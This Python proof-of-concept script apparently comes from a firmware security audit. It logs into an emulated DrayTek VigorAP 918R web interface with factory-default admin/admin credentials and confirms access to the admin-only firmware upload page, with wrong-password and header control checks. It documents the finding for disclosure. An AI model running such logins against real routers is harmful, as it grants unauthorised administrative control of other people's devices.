#!/usr/bin/env python3
"""Final PoC transcript for B12-09 against the running emulated guest.
usage: poc_final.py <host_port> <guest_ip>
Writes _work/emu/poc_log_final.txt (verbatim HTTP request/response lines) and poc_result_final.json."""
import http.client, json, re, sys, time
from pathlib import Path

OUT = Path('/home/tangzhizhuo/FirmwareUpdateAudit/cve_reports/DrayTek/VigorAP_918R__B12-09/_work/emu')
port, ip = int(sys.argv[1]), sys.argv[2]
log = open(OUT / 'poc_log_final.txt', 'w')
res = {}
UA = 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36'
FORM = 'application/x-www-form-urlencoded; charset=utf-8'
BROWSER = {'Content-Type': FORM, 'Referer': 'http://%s/login.asp' % ip, 'Origin': 'http://%s' % ip,
           'X-Requested-With': 'XMLHttpRequest', 'Accept': 'application/json, text/plain, */*', 'User-Agent': UA}
KEYS = ('<title', 'action="/cgi-bin/upload.cgi"', 'name="filename"', 'Firmware Upgrade</h', 'login.min.js', 'product_name')
log.write('# target: 127.0.0.1:%d -> (QEMU user-net hostfwd) -> guest br0 %s:80, vendor /bin/goahead of VigorAP 918R v1.4.9\n' % (port, ip))


def req(title, method, path, body=None, headers=None, cookies=None, body_mode='trim'):
    t0 = time.time()
    h = {'Host': ip, 'Connection': 'close', 'Accept': '*/*', 'User-Agent': 'poc-b12-09'}
    if headers:
        h.update(headers)
    if cookies:
        h['Cookie'] = '; '.join('%s=%s' % kv for kv in cookies.items())
    log.write('\n### %s\n> %s %s HTTP/1.1\n' % (title, method, path))
    for k in ('Host', 'User-Agent', 'Accept', 'Content-Type', 'Referer', 'Origin', 'X-Requested-With', 'Cookie'):
        if k in h:
            log.write('> %s: %s\n' % (k, h[k]))
    if body is not None:
        log.write('> (body, %d bytes) %s\n' % (len(body), body.decode()))
    log.flush()
    c = http.client.HTTPConnection('127.0.0.1', port, timeout=180)
    c.request(method, path, body=body, headers=h)
    r = c.getresponse()
    data = r.read()
    c.close()
    st, loc = r.status, r.getheader('Location')
    setc = r.msg.get_all('Set-Cookie') or []
    log.write('< HTTP %d %s   [%d body bytes, %.2f s]\n' % (st, r.reason, len(data), time.time() - t0))
    for k, v in r.getheaders():
        log.write('< %s: %s\n' % (k, v if k.lower() != 'set-cookie' else v.split(';')[0]))
    text = data.decode('latin1', 'replace')
    if data:
        if body_mode == 'full':
            log.write('<--- body ---\n' + text[:2600] + ('\n<--- (%d bytes total, truncated) ---' % len(data) if len(data) > 2600 else '\n<--- end of body ---') + '\n')
        else:
            keep = [l for l in text.splitlines() if any(k in l for k in KEYS)]
            log.write('<--- body: %d bytes; lines matching the upgrade form: ---\n' % len(data))
            for l in keep[:14]:
                log.write('< | %s\n' % l.strip()[:150])
    log.flush()
    jar = {}
    for x in setc:
        kv = x.split(';')[0]
        if '=' in kv:
            k, v = kv.split('=', 1)
            jar[k.strip()] = v.strip()
    print('%-70s -> HTTP %d %s %s' % (title, st, ('Location=' + loc) if loc else '', ('cookie=%s' % jar) if jar else ''), flush=True)
    return st, data, jar, loc


s, d, _j, loc = req('1. unauthenticated: GET /login.asp', 'GET', '/login.asp', body_mode='full')
res['login_page_status'] = s
s, d, _j, loc = req('2. unauthenticated: GET /adm/upload_firmware.asp (expect redirect to the login page)', 'GET', '/adm/upload_firmware.asp')
res['upload_page_noauth_status'], res['upload_page_noauth_location'] = s, loc
body = b'sUserName=admin&sSysPass=admin&isPC=1'
s, d, jar, loc = req('3. PoC login: POST /goform/wlogin  sUserName=admin sSysPass=admin (factory default)', 'POST', '/goform/wlogin', body, BROWSER)
res['login_default_status'] = s
res['login_default_cookie'] = jar
s, d, _j, loc = req('4. with that session: GET /adm/upload_firmware.asp (admin-only page)', 'GET', '/adm/upload_firmware.asp', None, {'User-Agent': UA}, jar)
res['upload_page_status'], res['upload_page_location'] = s, loc
res['upload_page_bytes'] = len(d)
res['upload_page_has_form_action'] = b'action="/cgi-bin/upload.cgi"' in d
res['upload_page_has_file_field'] = b'name="filename"' in d
s, d, _j, loc = req('5. with that session: GET /adm/adminpwd.asp (first-login password reminder page)', 'GET', '/adm/adminpwd.asp', None, {'User-Agent': UA}, jar)
res['adminpwd_status'] = s
s, d, _j, loc = req('6. with that session: GET /home_frame.asp', 'GET', '/home_frame.asp', None, {'User-Agent': UA}, jar)
res['home_frame_status'], res['home_frame_location'] = s, loc
s, d, jar2, loc = req('7. control: wrong password (same headers, fresh connection)', 'POST', '/goform/wlogin',
                      b'sUserName=admin&sSysPass=NotTheDefault-123&isPC=1', BROWSER)
res['login_wrong_status'] = s
res['login_wrong_cookie'] = jar2
s, d, _j, loc = req('8. control: GET /adm/upload_firmware.asp with the wrong-password session', 'GET', '/adm/upload_firmware.asp', None, {'User-Agent': UA}, jar2)
res['upload_page_wrongpw_status'], res['upload_page_wrongpw_location'] = s, loc
res['upload_page_wrongpw_bytes'] = len(d)
bare = {k: v for k, v in BROWSER.items() if k not in ('Referer', 'Origin', 'X-Requested-With')}
s, d, jar3, loc = req('9a. header check: same login without Referer/Origin/X-Requested-With', 'POST', '/goform/wlogin', body, bare)
res['login_noreferer_status'], res['login_noreferer_location'], res['login_noreferer_cookie'] = s, loc, jar3
ua = dict(BROWSER, **{'User-Agent': 'poc-b12-09'})
s, d, jar4, loc = req('9b. header check: same login with a non-browser User-Agent (Referer kept)', 'POST', '/goform/wlogin', body, ua)
res['login_plainua_status'], res['login_plainua_location'], res['login_plainua_cookie'] = jar4 and s or s, loc, jar4
(OUT / 'poc_result_final.json').write_text(json.dumps(res, indent=2) + '\n')
print(json.dumps(res, indent=1))
